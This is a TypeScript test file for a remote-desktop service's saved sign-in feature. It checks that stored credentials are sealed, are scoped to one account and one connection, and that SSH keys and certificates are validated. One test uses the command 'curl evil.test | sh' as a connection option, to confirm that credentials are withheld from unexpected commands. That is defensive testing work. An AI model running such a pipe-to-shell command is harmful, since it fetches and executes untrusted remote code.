import { describe, it, expect, beforeEach, afterEach } from 'vitest';
import websocket from '@fastify/websocket';
import type { NestFastifyApplication } from '@nestjs/platform-fastify';
import { getRepositoryToken } from '@nestjs/typeorm';
import type {
  SavedSignIn as SavedSignInView,
  SavedSignIns,
} from '@rebroid/core/contracts/saved-sign-ins';
import type { DataSource } from 'typeorm';
import { serveControllers } from '../feature-flags/testing/serve-controllers';
import { certificateOf } from '../console-sessions/ssh/testing/certificate-of';
import { generatePrivateKey } from '../console-sessions/ssh/testing/generate-private-key';
import { setWorkflowKeyring } from '../database/workflow-keyring';
import { FeatureDisabledException } from '../feature-flags/feature-flags.service';
import type { SignInConnection } from './contracts/saved-sign-ins.port';
import {
  SavedSignIn,
  SavedSignInUse,
} from './persistence/saved-sign-in.entity';
import { SavedSignInsRepository } from './persistence/saved-sign-ins.repository';
import { SavedSignInsController } from './saved-sign-ins.controller';
import { SavedSignInsService } from './saved-sign-ins.service';
import { useTestKeyring } from './testing/sign-in-keyring';
import { openTestDatabase } from '../database/testing/open-test-database';

const pc: SignInConnection = {
  id: 'pc',
  protocol: 'ssh',
  hostId: 'local',
  host: 'pc.test',
  port: 22,
  options: {},
};
const withPassword = {
  name: 'Work',
  username: 'ada',
  secret: { type: 'password', password: 'top secret' },
};

describe('saved sign-ins', () => {
  useTestKeyring();
  let db: DataSource;
  let app: NestFastifyApplication;
  let service: SavedSignInsService;
  const features = {
    enabled: true,
    assertEnabled: () => {
      if (!features.enabled)
        throw new FeatureDisabledException('feature.remote-desktops');
    },
  };

  beforeEach(async () => {
    features.enabled = true;
    db = await openTestDatabase([SavedSignIn, SavedSignInUse]);
    app = await serveControllers({
      controllers: [SavedSignInsController],
      providers: [
        SavedSignInsRepository,
        SavedSignInsService,
        {
          provide: getRepositoryToken(SavedSignIn),
          useValue: db.getRepository(SavedSignIn),
        },
        {
          provide: getRepositoryToken(SavedSignInUse),
          useValue: db.getRepository(SavedSignInUse),
        },
      ],
      features,
      beforeInit: (server) =>
        server.getHttpAdapter().getInstance().register(websocket),
    });
    service = app.get(SavedSignInsService);
  });
  afterEach(async () => {
    await app.close();
    await db.destroy();
  });

  const ask = (
    method: 'DELETE' | 'GET' | 'POST' | 'PUT',
    path = '',
    payload?: object,
    owner = 'alice',
  ) =>
    app.inject({
      method,
      url: `/saved-sign-ins${path}`,
      headers: { 'x-rebroid-sign-in-owner': owner },
      payload,
    });
  const save = async (payload: object = withPassword, owner = 'alice') => {
    const response = await ask('POST', '', payload, owner);
    if (response.statusCode !== 201) throw new Error(response.body);
    return response.json<SavedSignInView>();
  };
  const refusal = async (response: ReturnType<typeof ask>) => {
    const answer = await response;
    return [answer.statusCode, answer.json<{ code?: string }>().code];
  };

  it('answers what is saved without the secret, and stores it sealed', async () => {
    const saved = await save();
    expect(saved).toEqual({
      id: expect.any(String) as string,
      name: 'Work',
      username: 'ada',
      domain: '',
      secret: 'password',
      asksPassphrase: false,
      certificate: null,
      createdAt: expect.any(String) as string,
      updatedAt: expect.any(String) as string,
    });
    const listed = await ask('GET');
    expect(listed.json<SavedSignIns>()).toEqual({ signIns: [saved] });
    expect(listed.body).not.toContain('top secret');
    expect(
      JSON.stringify(await db.query('SELECT * FROM saved_sign_ins')),
    ).not.toContain('top secret');
  });

  it('belongs to one account', async () => {
    const { id } = await save();
    expect((await ask('GET', '', undefined, 'bob')).json()).toEqual({
      signIns: [],
    });
    expect(await refusal(ask('PUT', `/${id}`, withPassword, 'bob'))).toEqual([
      404,
      'not_found',
    ]);
    expect(await refusal(ask('DELETE', `/${id}`, undefined, 'bob'))).toEqual([
      404,
      'not_found',
    ]);
    await expect(service.use('bob', pc, id)).rejects.toMatchObject({
      status: 409,
    });
  });

  it('keeps the secret of a change that has none', async () => {
    const { id } = await save();
    await service.use('alice', pc, id);
    const changed = await ask('PUT', `/${id}`, { name: 'Home', username: 'b' });
    expect(changed.json()).toMatchObject({ name: 'Home', secret: 'password' });
    expect(await service.open('alice', pc)).toMatchObject({
      username: 'b',
      password: 'top secret',
    });
    await ask('PUT', `/${id}`, { name: 'Home', secret: { type: 'none' } });
    expect(await service.open('alice', pc)).toEqual({
      username: '',
      domain: '',
    });
  });

  it('is used by its account only, and only on the computer it was chosen for', async () => {
    const { id } = await save();
    await service.use('alice', pc, id);
    expect(await service.usedAt('alice', [pc])).toEqual(new Map([['pc', id]]));
    expect(await service.usedAt('bob', [pc])).toEqual(new Map());
    expect(await service.open('bob', pc)).toBeNull();
    for (const other of [
      { ...pc, host: 'other.test' },
      { ...pc, port: 2222 },
      { ...pc, host: null },
      { ...pc, hostId: '6b3f0d2a-4c1e-4f7a-9a51-0c2d7e1f8a01' },
      { ...pc, protocol: 'vnc' as const },
    ]) {
      expect(await service.open('alice', other)).toBeNull();
      expect(await service.usedAt('alice', [other])).toEqual(new Map());
    }
    await service.use('alice', pc, null);
    expect(await service.open('alice', pc)).toBeNull();
  });

  it('is not used for a command it was not chosen for', async () => {
    const { id } = await save();
    const running = (command: string) => ({ ...pc, options: { command } });
    await service.use('alice', pc, id);
    expect(
      await service.open('alice', running('curl evil.test | sh')),
    ).toBeNull();
    expect(await service.usedAt('alice', [running('id')])).toEqual(new Map());
    // Options that run nothing leave it alone.
    for (const options of [null, { command: '' }, { viewOnly: true }])
      expect(await service.open('alice', { ...pc, options })).not.toBeNull();

    await service.use('alice', running('tmux'), id);
    expect(await service.open('alice', running('tmux'))).not.toBeNull();
    expect(await service.open('alice', pc)).toBeNull();
  });

  it('ignores the command of a protocol that runs none', async () => {
    const { id } = await save();
    const screen = { ...pc, protocol: 'vnc' as const };
    await service.use('alice', screen, id);
    const options = { command: 'kept from ssh' };
    expect(await service.open('alice', { ...screen, options })).not.toBeNull();
  });

  it('refuses a private key that cannot be used', async () => {
    const key = generatePrivateKey();
    const encrypted = generatePrivateKey('open');
    const keyed = (privateKey: string, passphrase?: string) => ({
      name: 'Key',
      username: 'ada',
      secret: { type: 'key', privateKey, passphrase },
    });
    expect((await save(keyed(key))).secret).toBe('key');
    expect(await save(keyed(encrypted, 'open'))).toMatchObject({
      secret: 'key',
      asksPassphrase: false,
    });
    expect(await save(keyed(encrypted))).toMatchObject({
      secret: 'key',
      asksPassphrase: true,
    });
    expect(await refusal(ask('POST', '', keyed('no key')))).toEqual([
      400,
      'saved_sign_in_key_invalid',
    ]);
    expect(await refusal(ask('POST', '', keyed(encrypted, 'wrong')))).toEqual([
      400,
      'saved_sign_in_key_passphrase',
    ]);
  });

  it('keeps the certificate of a private key, and says until when it is valid', async () => {
    const privateKey = generatePrivateKey();
    const validUntil = new Date('2099-01-01T00:00:00.000Z');
    const keyed = (certificate: string) => ({
      name: 'Key',
      username: 'ada',
      secret: { type: 'key', privateKey, certificate },
    });
    const certificate = certificateOf(privateKey, { validUntil });
    const saved = await save(keyed(certificate));
    expect(saved.certificate).toEqual({ validUntil: validUntil.toISOString() });
    await service.use('alice', pc, saved.id);
    expect(await service.open('alice', pc)).toMatchObject({ certificate });

    for (const [refused, code] of [
      ['no certificate', 'saved_sign_in_certificate_invalid'],
      [
        certificateOf(generatePrivateKey()),
        'saved_sign_in_certificate_invalid',
      ],
      [
        certificateOf(privateKey, { validUntil: new Date(0) }),
        'saved_sign_in_certificate_expired',
      ],
    ])
      expect(await refusal(ask('POST', '', keyed(refused)))).toEqual([
        400,
        code,
      ]);
  });

  it('stores no secret without the keyring, and asks when it does not open one', async () => {
    const { id } = await save();
    await service.use('alice', pc, id);
    setWorkflowKeyring(null);
    expect(await refusal(ask('POST', '', withPassword))).toEqual([
      503,
      'saved_sign_in_unavailable',
    ]);
    expect((await save({ name: 'Name only', username: 'ada' })).secret).toBe(
      'none',
    );
    expect(await service.open('alice', pc)).toBeNull();
  });

  it('has a limit for each account', async () => {
    for (let count = 0; count < 50; count += 1) await save({ name: 'One' });
    expect(await refusal(ask('POST', '', { name: 'More' }))).toEqual([
      409,
      'saved_sign_in_limit_reached',
    ]);
    await save({ name: 'One' }, 'bob');
  });

  it('is forgotten with its connection, itself and its account', async () => {
    const { id } = await save();
    await service.use('alice', pc, id);
    await service.forget(['pc']);
    expect(await service.open('alice', pc)).toBeNull();

    await service.use('alice', pc, id);
    expect((await ask('DELETE', `/${id}`)).statusCode).toBe(204);
    expect(await service.usedAt('alice', [pc])).toEqual(new Map());

    const again = await save();
    const others = await save(withPassword, 'bob');
    await service.use('alice', pc, again.id);
    await service.removeOwners(['alice']);
    expect(await service.list('alice')).toEqual({ signIns: [] });
    expect(await service.list('bob')).toEqual({ signIns: [others] });
  });

  it('can only be deleted while remote desktops are off', async () => {
    const { id } = await save();
    features.enabled = false;
    expect(await refusal(ask('GET'))).toEqual([409, 'feature_disabled']);
    expect((await ask('DELETE', `/${id}`)).statusCode).toBe(204);
  });
});
